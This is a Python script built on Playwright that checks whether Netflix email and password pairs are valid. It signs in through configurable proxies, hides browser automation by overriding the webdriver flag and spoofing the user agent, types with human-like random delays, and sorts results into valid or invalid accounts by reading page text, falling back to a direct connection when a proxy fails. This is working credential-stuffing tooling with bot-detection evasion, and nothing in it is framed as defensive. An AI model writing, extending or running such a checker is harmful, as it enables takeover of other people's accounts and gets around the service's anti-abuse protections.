import asyncio
import os
import random
from urllib.parse import urlparse
from playwright.async_api import async_playwright

PROXY_SERVER = os.environ.get("PROXY_SERVER", "").strip()
PROXY_USERNAME = os.environ.get("PROXY_USERNAME", "").strip()
PROXY_PASSWORD = os.environ.get("PROXY_PASSWORD", "").strip()
ALLOW_DIRECT_FALLBACK = os.environ.get("ALLOW_DIRECT_FALLBACK", "true").strip().lower() in (
    "1",
    "true",
    "yes",
)


def _parse_proxy_config() -> dict | None:
    raw = PROXY_SERVER.replace("[", "").replace("]", "").strip()
    if not raw:
        return None

    if "://" not in raw and "@" not in raw:
        parts = raw.split(":")
        if len(parts) == 4:
            host, port, user, pwd = parts
            return {
                "server": f"http://{host.strip()}:{port.strip()}",
                "username": PROXY_USERNAME or user.strip(),
                "password": PROXY_PASSWORD or pwd.strip(),
            }
        if len(parts) == 2:
            host, port = parts
            cfg = {"server": f"http://{host.strip()}:{port.strip()}"}
            if PROXY_USERNAME:
                cfg["username"] = PROXY_USERNAME
            if PROXY_PASSWORD:
                cfg["password"] = PROXY_PASSWORD
            return cfg

    candidate = raw if "://" in raw else f"http://{raw}"
    parsed = urlparse(candidate)

    if parsed.hostname and parsed.port:
        scheme = parsed.scheme or "http"
        server = f"{scheme}://{parsed.hostname}:{parsed.port}"
        username = PROXY_USERNAME or (parsed.username or "")
        password = PROXY_PASSWORD or (parsed.password or "")
        cfg: dict[str, str] = {"server": server}
        if username:
            cfg["username"] = username
        if password:
            cfg["password"] = password
        return cfg

    cfg = {"server": raw}
    if PROXY_USERNAME:
        cfg["username"] = PROXY_USERNAME
    if PROXY_PASSWORD:
        cfg["password"] = PROXY_PASSWORD
    return cfg


async def _human_sleep(min_sec: float = 1.5, max_sec: float = 3.5) -> None:
    await asyncio.sleep(random.uniform(min_sec, max_sec))


async def _find_visible_input(page, selectors: list[str], timeout_ms: int = 10000):
    for sel in selectors:
        loc = page.locator(sel).first
        try:
            await loc.wait_for(state="visible", timeout=timeout_ms)
            return loc
        except Exception:
            continue
    return None


async def _type_humanly(locator, value: str) -> None:
    try:
        await locator.scroll_into_view_if_needed(timeout=6000)
    except Exception:
        pass
    await _human_sleep(0.4, 1.0)
    try:
        await locator.click(timeout=8000)
    except Exception:
        await locator.click(force=True, timeout=8000)
    await _human_sleep(0.3, 0.8)
    try:
        await locator.fill("", timeout=5000)
    except Exception:
        pass
    await locator.press_sequentially(value, delay=random.randint(70, 140))
    await _human_sleep(0.5, 1.2)


async def _submit_form(page) -> None:
    btn_selectors = [
        'button[type="submit"]',
        'button:has-text("Continue")',
        'button:has-text("Sign In")',
        'button:has-text("Next")',
        'button:has-text("Send Code")',
        'button:has-text("Send Sign-In Code")',
    ]
    for sel in btn_selectors:
        btn = page.locator(sel).first
        try:
            if await btn.count() > 0 and await btn.is_visible():
                await _human_sleep(0.4, 1.0)
                try:
                    await btn.click(timeout=6000)
                except Exception:
                    await btn.click(force=True, timeout=6000)
                return
        except Exception:
            continue
    await page.keyboard.press("Enter")


async def _run_signin_attempt(p, email: str, password: str, proxy_cfg: dict | None) -> tuple[bool, str]:
    browser = None
    context = None
    try:
        print(f"[validator] Launching chromium (proxy={'yes' if proxy_cfg else 'no'})...", flush=True)
        browser = await p.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox",
                "--disable-setuid-sandbox",
                "--disable-dev-shm-usage",
                "--disable-gpu",
                "--no-zygote",
                "--disable-blink-features=AutomationControlled",
            ],
        )
        context = await browser.new_context(
            proxy=proxy_cfg,
            viewport={"width": 1366, "height": 768},
            locale="en-US",
            timezone_id="America/New_York",
            user_agent=(
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/131.0.0.0 Safari/537.36"
            ),
        )
        await context.add_init_script(
            "Object.defineProperty(navigator, 'webdriver', { get: () => undefined });"
        )
        page = await context.new_page()
        page.set_default_timeout(25000)

        print("[validator] Warmup: visiting netflix.com home first...", flush=True)
        try:
            await page.goto("https://www.netflix.com/", wait_until="domcontentloaded", timeout=25000)
            await _human_sleep(2.0, 3.5)
        except Exception as warm_err:
            print(f"[validator] Warmup note: {warm_err}", flush=True)

        print(f"[validator] Navigating to netflix.com/login for {email}", flush=True)
        await page.goto("https://www.netflix.com/login", wait_until="domcontentloaded", timeout=35000)
        await _human_sleep(2.5, 4.5)

        email_input = await _find_visible_input(
            page,
            [
                'input[name="userLoginId"]',
                'input[data-uia="login-field"]',
                'input[autocomplete="email"]',
                'input[type="email"]',
                'input[type="text"]',
            ],
            timeout_ms=10000,
        )
        if not email_input:
            snippet = " ".join((await page.inner_text("body")).split())[:180]
            return False, f"Transient/no email field on {page.url} | {snippet}"

        await _type_humanly(email_input, email)
        await _submit_form(page)
        await _human_sleep(2.5, 4.5)

        pw_input = await _find_visible_input(
            page,
            [
                'input[name="password"]',
                'input[data-uia="password-field"]',
                'input[data-uia="field-password"]',
                'input[autocomplete="current-password"]',
                'input[autocomplete="password"]',
                'input[type="password"]',
            ],
            timeout_ms=5000,
        )
        if pw_input and password:
            await _type_humanly(pw_input, password)
            await _submit_form(page)
            await _human_sleep(3.0, 5.0)

        current_url = page.url.lower()
        body_text = " ".join((await page.inner_text("body")).lower().split())

        invalid_markers = [
            "incorrect password",
            "wrong password",
            "sorry, we can't find an account",
            "can't find an account with this email",
            "no account found with this email",
            "doesn't match our records",
        ]
        if any(m in body_text for m in invalid_markers):
            return False, f"Invalid credentials on {current_url}"

        code_or_logged_in_markers = [
            "enter the code",
            "code we sent",
            "sign-in code",
            "verification code",
            "check your email",
            "check your phone",
            "send code",
            "who's watching?",
            "manage profiles",
            "add profile",
        ]
        if (
            any(path in current_url for path in ["/browse", "/youraccount", "/profiles", "/manageprofiles"])
            or any(m in body_text for m in code_or_logged_in_markers)
        ):
            return True, f"Valid / code sent ({current_url})"

        if "something went wrong" in body_text or "try again" in body_text:
            return False, f"Transient page error on {current_url} | {body_text[:160]}"

        return False, f"Transient/unclear page url={current_url} | text={body_text[:160]}"

    except Exception as e:
        return False, f"Transient error: {type(e).__name__}: {e}"
    finally:
        if context:
            try:
                await context.close()
            except Exception:
                pass
        if browser:
            try:
                await browser.close()
            except Exception:
                pass


async def check_netflix_credentials(email: str, password: str) -> tuple[bool, str]:
    proxy_cfg = _parse_proxy_config()
    print(f"[validator] Starting check for {email} | proxy_configured={bool(proxy_cfg)}", flush=True)

    async with async_playwright() as p:
        ok, reason = await _run_signin_attempt(p, email, password, proxy_cfg)
        print(f"[validator] Attempt 1 (proxy) ok={ok} reason={reason}", flush=True)

        should_retry_direct = (
            (not ok)
            and proxy_cfg is not None
            and ALLOW_DIRECT_FALLBACK
            and ("invalid credentials" not in reason.lower())
        )
        if should_retry_direct:
            await _human_sleep(1.5, 3.0)
            print(f"[validator] Retrying direct for {email}...", flush=True)
            ok2, reason2 = await _run_signin_attempt(p, email, password, None)
            print(f"[validator] Attempt 2 (direct) ok={ok2} reason={reason2}", flush=True)
            if ok2:
                return True, f"{reason2} (direct fallback)"
            return False, f"Proxy: {reason} | Direct: {reason2}"

        return ok, reason
